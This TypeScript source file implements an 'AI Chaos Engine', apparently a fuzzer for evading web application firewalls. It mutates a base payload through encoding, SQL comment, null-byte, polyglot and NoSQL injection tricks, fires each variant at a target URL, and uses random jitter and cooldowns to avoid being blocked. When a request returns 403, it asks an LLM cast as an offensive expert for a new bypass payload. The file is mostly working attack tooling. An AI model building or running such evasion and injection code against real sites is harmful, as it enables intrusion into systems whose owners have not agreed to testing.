import Groq from "groq-sdk";
import axios from "axios";
import fs from "fs/promises";
import path from "path";

/**
 * MutationLibrary
 * Contains advanced polymorphic mutation patterns for security testing.
 */
class MutationLibrary {
  static hexEncode(payload: string): string {
    return payload.split("").map((c) => "0x" + c.charCodeAt(0).toString(16)).join("");
  }

  static doubleUrlEncode(payload: string): string {
    return encodeURIComponent(encodeURIComponent(payload));
  }

  static sqlCommentInjection(payload: string): string {
    return payload.replace(/ /g, "/**/");
  }

  static unicodeBypass(payload: string): string {
    return payload.split("").map(c => `\\u00${c.charCodeAt(0).toString(16)}`).join("");
  }

  static nullByteInjection(payload: string): string {
    return payload + "%00";
  }

  static polyglotPayload(payload: string): string {
    return `/*--'--"> */ ${payload}`;
  }

  static noSqlSyntax(payload: string): string {
    return `{"$ne": null, "query": "${payload}"}`;
  }

  static spaceToPlus(payload: string): string {
    return payload.replace(/ /g, "+");
  }

  static base64Encode(payload: string): string {
    return Buffer.from(payload).toString('base64');
  }

  static caseToggling(payload: string): string {
    return payload.split("").map((c, i) => i % 2 === 0 ? c.toUpperCase() : c.toLowerCase()).join("");
  }

  static getMutations(basePayload: string): string[] {
    return [
      basePayload,
      this.hexEncode(basePayload),
      this.doubleUrlEncode(basePayload),
      this.sqlCommentInjection(basePayload),
      this.unicodeBypass(basePayload),
      this.nullByteInjection(basePayload),
      this.polyglotPayload(basePayload),
      this.noSqlSyntax(basePayload),
      this.spaceToPlus(basePayload),
      this.base64Encode(basePayload),
      this.caseToggling(basePayload),
      this.sqlCommentInjection(this.doubleUrlEncode(basePayload)),
    ];
  }
}

interface Finding {
  payload: string;
  status: number;
  latency: number;
  timestamp: string;
  type: string;
}

/**
 * AI Chaos Engine
 * High-end offensive AI engine for security testing.
 */
export class AIChaosEngine {
  private groq: Groq;
  private targetUrl: string;
  private findingsPath = path.join(process.cwd(), "chaos_findings.json");
  private consecutiveBlocks = 0;
  private maxBlocksBeforeCooldown = 3;

  constructor(targetUrl: string) {
    this.groq = new Groq({
      apiKey: process.env.GROQ_API_KEY,
    });
    this.targetUrl = targetUrl;
  }

  private async logFinding(finding: Finding) {
    try {
      let findings: Finding[] = [];
      try {
        const data = await fs.readFile(this.findingsPath, "utf-8");
        findings = JSON.parse(data);
      } catch (e) {}
      
      findings.push(finding);
      await fs.writeFile(this.findingsPath, JSON.stringify(findings, null, 2));
    } catch (error) {
      console.error("[CHAOS_LOG_ERROR]", error);
    }
  }

  private async getAIBypassStrategy(currentPayload: string, responseStatus: number): Promise<string> {
    try {
      const completion = await this.groq.chat.completions.create({
        messages: [
          {
            role: "system",
            content: "You are a senior cybersecurity offensive expert. Suggest a bypass strategy for a WAF that returned a specific status code.",
          },
          {
            role: "user",
            content: `The payload "${currentPayload}" returned a status code of ${responseStatus}. Suggest a polymorphic mutation or bypass technique to evade this protection. Respond with ONLY the suggested payload.`,
          },
        ],
        model: "llama3-8b-8192",
      });

      return completion.choices[0]?.message?.content?.trim() || currentPayload;
    } catch (error) {
      console.error(`[${new Date().toISOString()}] [AI_ERROR] Failed to consult Groq:`, error);
      return currentPayload;
    }
  }

  async exportFindingsSummary() {
    try {
      const data = await fs.readFile(this.findingsPath, "utf-8");
      const findings: Finding[] = JSON.parse(data);
      return {
        total_vulnerabilities: findings.length,
        critical_crashes: findings.filter(f => f.status === 500).length,
        time_based_injections: findings.filter(f => f.latency > 2000).length,
        last_updated: new Date().toISOString(),
        raw_data: findings
      };
    } catch (e) {
      return { message: "No findings available." };
    }
  }

  async executeChaos(basePayload: string) {
    const mutations = MutationLibrary.getMutations(basePayload);
    
    console.log(`[${new Date().toISOString()}] [CHAOS_START] Target: ${this.targetUrl}`);

    for (let i = 0; i < mutations.length; i++) {
      if (this.consecutiveBlocks >= this.maxBlocksBeforeCooldown) {
        console.warn(`[${new Date().toISOString()}] [COOLDOWN] Too many 403s. Shifting strategy and cooling down...`);
        await new Promise(r => setTimeout(r, 10000)); // 10s cooldown
        this.consecutiveBlocks = 0;
      }

      const payload = mutations[i];
      const jitter = Math.floor(Math.random() * 2000) + 500;
      await new Promise((resolve) => setTimeout(resolve, jitter));

      try {
        const startTime = Date.now();
        const response = await axios.get(this.targetUrl, {
          params: { query: payload },
          timeout: 5000,
          validateStatus: () => true,
        });
        const duration = Date.now() - startTime;

        console.log(`[${new Date().toISOString()}] [REQUEST] Status: ${response.status} | Latency: ${duration}ms`);

        if (response.status === 403) {
          this.consecutiveBlocks++;
          const aiPayload = await this.getAIBypassStrategy(payload, 403);
          if (!mutations.includes(aiPayload)) mutations.push(aiPayload);
        } else {
          this.consecutiveBlocks = 0;
          if (response.status === 500 || duration > 2000) {
            await this.logFinding({
              payload,
              status: response.status,
              latency: duration,
              timestamp: new Date().toISOString(),
              type: response.status === 500 ? "CRASH" : "TIME_INJECTION"
            });
          }
        }

      } catch (error: any) {
        if (error.code === 'ECONNABORTED') {
          await this.logFinding({
            payload,
            status: 408,
            latency: 5000,
            timestamp: new Date().toISOString(),
            type: "TIMEOUT"
          });
        }
      }
    }
    console.log(`[${new Date().toISOString()}] [CHAOS_COMPLETE] Execution finished.`);
  }
}
